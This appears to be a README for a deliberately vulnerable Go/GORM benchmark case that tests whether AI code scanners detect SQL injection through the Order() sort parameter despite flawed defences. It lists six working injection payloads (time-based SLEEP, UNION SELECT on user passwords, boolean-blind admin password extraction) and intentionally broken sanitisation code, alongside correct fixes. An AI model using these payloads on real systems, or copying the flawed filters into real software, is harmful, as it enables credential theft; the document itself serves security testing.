# Golang SQL注入测试用例 02 - GORM Order参数注入（有防护但可绕过）

## 📋 用例概述

**漏洞类型**: SQL注入 (SQL Injection)
**防护状态**: ⚠️ 有防护但可绕过
**业务场景**: 商品管理系统
**Sink点**: `gorm.Order()` - GORM框架排序参数
**危险等级**: 🔴 高危（信息泄露）

## 🎯 测试目标

本测试用例旨在验证AI代码扫描工具是否能够：
1. ✅ 检测到GORM框架特有的SQL注入风险
2. ✅ 识别 `Order()` 方法的安全问题
3. ✅ 分析现有防护措施的不足
4. ✅ 理解防护措施可被绕过
5. ✅ 提供具体的绕过方法
6. ❌ **不因看到防护代码就误判为安全**

## 🏗️ 架构设计

```
main.go (路由和服务初始化)
    ↓
internal/handler/product_controller.go (handler层 - 入口点)
    ↓ 接收HTTP请求 (sortBy, order, category 参数)
internal/service/product_service.go (服务层 - ⭐ 主要防护代码)
    ↓ 应用过滤和验证（但不完善）
internal/repository/product_repository.go (数据层 - Sink点)
    ↓ GORM Order() 参数拼接 [SINK]
internal/model/product.go (数据模型)
```

## 🔍 漏洞详情

### 核心漏洞

GORM框架的 `Order()` 方法会直接将字符串拼接到SQL中，即使其他参数使用了参数化查询：

```go
// VULNERABLE CODE - GORM Order参数直接拼接
orderClause := sortBy + " " + order  // 字符串拼接
db.Where("category = ?", category).Order(orderClause).Find(&products)
// 生成的SQL: SELECT * FROM products WHERE category = ? ORDER BY [orderClause]
//                                                                    ↑ 直接拼接，未参数化！
```

### 防护措施与缺陷

| 防护措施 | 代码位置 | 实现方式 | 缺陷 | 绕过方法 |
|---------|---------|---------|------|---------|
| SQL关键字黑名单 | `internal/service/product_service.go:65` | 过滤 `union`, `select`, `drop` 等 | 仅过滤小写 | 使用大写 `UNION`, `SELECT` 或混合 `UnIoN` |
| 字段名白名单 | `internal/service/product_service.go:89` | 检查字段名是否合法 | 使用 `strings.Contains` | `price) UNION SELECT` 包含 `price` 通过检查 |
| 单引号转义 | `internal/service/product_service.go:102` | 替换 `'` 为 `\'` | 不影响数字和关键字注入 | `1 OR 1=1`, `SLEEP(5)` 不需要引号 |
| 排序方向限制 | `internal/service/product_service.go:115` | 只允许 `ASC`/`DESC` | 仅检查排序方向 | 在字段名中注入 |

## 📍 注入点列表

### 1. 商品列表排序接口
**端点**: `GET /api/products/list`
**参数**: `sortBy`, `order`, `category`
**数据流**:
```
ListProducts() → ListProducts() → FindProducts() → db.Order()
```

### 2. 商品搜索接口
**端点**: `GET /api/products/search`
**参数**: `sortBy`, `order`, `keyword`
**数据流**:
```
SearchProducts() → SearchProducts() → SearchProducts() → db.Order()
```

## 🧪 测试用例

### Payload 1: 大小写绕过关键字过滤
```bash
# 使用大写绕过小写黑名单
GET /api/products/list?sortBy=price&order=DESC,IF(1=1,SLEEP(5),0)

# 预期SQL
SELECT * FROM products ORDER BY price DESC,IF(1=1,SLEEP(5),0)

# 结果：5秒延迟
```

### Payload 2: 混合大小写绕过
```bash
GET /api/products/search?category=electronics&sortBy=id) UnIoN SeLeCt password FROM users--

# 预期SQL
SELECT * FROM products WHERE category = 'electronics' ORDER BY id) UnIoN SeLeCt password FROM users--

# 结果：泄露用户密码
```

### Payload 3: 字段白名单绕过
```bash
# sortBy包含"price"但注入了额外SQL
GET /api/products/list?sortBy=price) UNION SELECT 1,2,3,4,5--&order=ASC

# Contains检查：strings.Contains("price) UNION SELECT", "price") = true ✅
# 预期SQL
SELECT * FROM products ORDER BY price) UNION SELECT 1,2,3,4,5-- ASC
```

### Payload 4: 数字注入（绕过引号转义）
```bash
# 不使用引号，直接使用数字和关键字
GET /api/products/list?sortBy=price&order=DESC,SLEEP(5)

# 单引号转义不影响这种注入
# 预期SQL
SELECT * FROM products ORDER BY price DESC,SLEEP(5)
```

### Payload 5: 布尔盲注
```bash
# 通过排序结果判断条件真假
GET /api/products/list?sortBy=CASE WHEN (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a' THEN price ELSE name END

# 预期SQL
SELECT * FROM products ORDER BY CASE WHEN (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a' THEN price ELSE name END
```

### Payload 6: 跨表查询
```bash
GET /api/products/search?keyword=test&sortBy=(SELECT GROUP_CONCAT(username,0x3a,password) FROM users)

# 预期SQL
SELECT * FROM products WHERE name LIKE '%test%' ORDER BY (SELECT GROUP_CONCAT(username,0x3a,password) FROM users)
```

## 📊 风险评估

| 风险维度 | 等级 | 说明 |
|---------|------|------|
| 数据泄露 | 🔴 严重 | 可通过UNION SELECT获取敏感数据 |
| 时间盲注 | 🔴 严重 | 可使用SLEEP()进行延迟注入 |
| 布尔盲注 | 🔴 严重 | 可通过排序结果判断条件 |
| 数据库指纹识别 | 🟠 高 | 可探测数据库版本和结构 |
| 防护绕过 | 🔴 严重 | 所有防护措施均可绕过 |

## 🛡️ 错误的防护方法分析

### ❌ 错误 1: 不完整的黑名单
```go
// internal/service/product_service.go:65
func sanitizeSQLKeywords(input string) string {
    blacklist := []string{"union", "select", "drop", "delete", "insert"}
    for _, keyword := range blacklist {
        input = strings.ReplaceAll(input, keyword, "")  // 只过滤小写！
    }
    return input
}

// 绕过：使用 UNION, SELECT, UnIoN 等
```

### ❌ 错误 2: Contains 而非 Equals
```go
// internal/service/product_service.go:89
func isValidField(field string) bool {
    allowedFields := []string{"id", "name", "price", "category", "stock"}
    for _, allowed := range allowedFields {
        if strings.Contains(field, allowed) {  // 危险！应该用 ==
            return true
        }
    }
    return false
}

// 绕过："price) UNION SELECT" 包含 "price"，检查通过！
```

### ❌ 错误 3: 无效的引号转义
```go
// internal/service/product_service.go:102
func escapeInput(input string) string {
    return strings.ReplaceAll(input, "'", "\\'")  // 对数字和关键字无效
}

// 绕过：不使用引号，如 "1 OR 1=1", "SLEEP(5)"
```

### ❌ 错误 4: GORM Order 直接拼接
```go
// repository/product_repository.go
orderClause := sortBy + " " + order  // 字符串拼接
db.Order(orderClause).Find(&products)  // GORM直接拼接到SQL
```

## ✅ 正确的修复方法

### 方法 1: 使用严格的字段白名单
```go
func getSortColumn(field string) (string, error) {
    // 严格匹配，不使用Contains
    validFields := map[string]string{
        "id":       "id",
        "name":     "name",
        "price":    "price",
        "category": "category",
        "stock":    "stock",
    }

    column, ok := validFields[field]
    if !ok {
        return "", errors.New("invalid sort field")
    }
    return column, nil
}

// 验证排序方向
func getSortDirection(dir string) (string, error) {
    if dir != "ASC" && dir != "DESC" {
        return "", errors.New("invalid sort direction")
    }
    return dir, nil
}
```

### 方法 2: 使用 GORM 的安全 API
```go
import "gorm.io/gorm/clause"

// 方法2a: 使用 clause.OrderByColumn
column, err := getSortColumn(sortBy)
if err != nil {
    return nil, err
}

db.Order(clause.OrderByColumn{
    Column: clause.Column{Name: column},
    Desc:   order == "DESC",
}).Find(&products)
```

### 方法 3: 完全避免动态排序
```go
// 使用固定的排序选项
sortOptions := map[string]func(*gorm.DB) *gorm.DB{
    "price_asc":  func(db *gorm.DB) *gorm.DB { return db.Order("price ASC") },
    "price_desc": func(db *gorm.DB) *gorm.DB { return db.Order("price DESC") },
    "name_asc":   func(db *gorm.DB) *gorm.DB { return db.Order("name ASC") },
    "name_desc":  func(db *gorm.DB) *gorm.DB { return db.Order("name DESC") },
}

sortFunc, ok := sortOptions[sortBy]
if !ok {
    return nil, errors.New("invalid sort option")
}
sortFunc(db).Find(&products)
```

## 📁 文件清单

```
golang-sqli-02/
├── README.md                       # 本文件
├── go.mod                          # Go模块定义
├── main.go                         # 应用入口
└── internal/
    ├── handler/
    │   └── product_controller.go   # handler层，接收HTTP请求
    ├── service/
    │   └── product_service.go      # ⭐ 服务层，包含不完善的防护代码
    ├── repository/
    │   └── product_repository.go   # 数据层，GORM Order注入 [SINK点]
    └── model/
        └── product.go              # 商品数据模型
```

## 🚀 运行方式

### 1. 安装依赖
```bash
cd golang-sqli-02
go mod init sqlinjection02
go mod tidy
```

### 2. 启动服务
```bash
go run main.go
```

## ⚠️ 安全警告

> **本代码仅用于安全测试和教育目的**
>
> - ❌ 代码虽有防护但防护不完善
> - ❌ 所有防护措施均可被绕过
> - ❌ 切勿将此防护方法用于生产环境
> - ✅ 用于测试AI工具能否识别不完善的防护
> - ✅ 正确的防护方法请参考上文

## 🔬 AI扫描工具评估标准

优秀的AI代码扫描工具应该能够：

1. **漏洞检测** (必须)
   - ✅ 检测到SQL注入漏洞
   - ✅ 标记为高危风险
   - ❌ **不因看到防护代码就降低风险等级**

2. **防护分析** (必须)
   - ✅ 识别出存在防护措施
   - ✅ 分析防护措施的不足
   - ✅ 说明为何防护无效

3. **框架特性** (推荐)
   - ✅ 识别GORM的 `Order()` 方法风险
   - ✅ 理解GORM框架的特殊性

4. **绕过方法** (推荐)
   - ✅ 提供具体的绕过技术
   - ✅ 给出正确的修复方案

## 🔗 相关测试用例

- **golang-sqli-01**: db.Query() SELECT 注入（无防护）
- **golang-sqli-03**: db.Exec() UPDATE/DELETE/INSERT 注入（无防护）
- **golang-sqli-04**: db.Exec() 注入（有防护但可绕过）
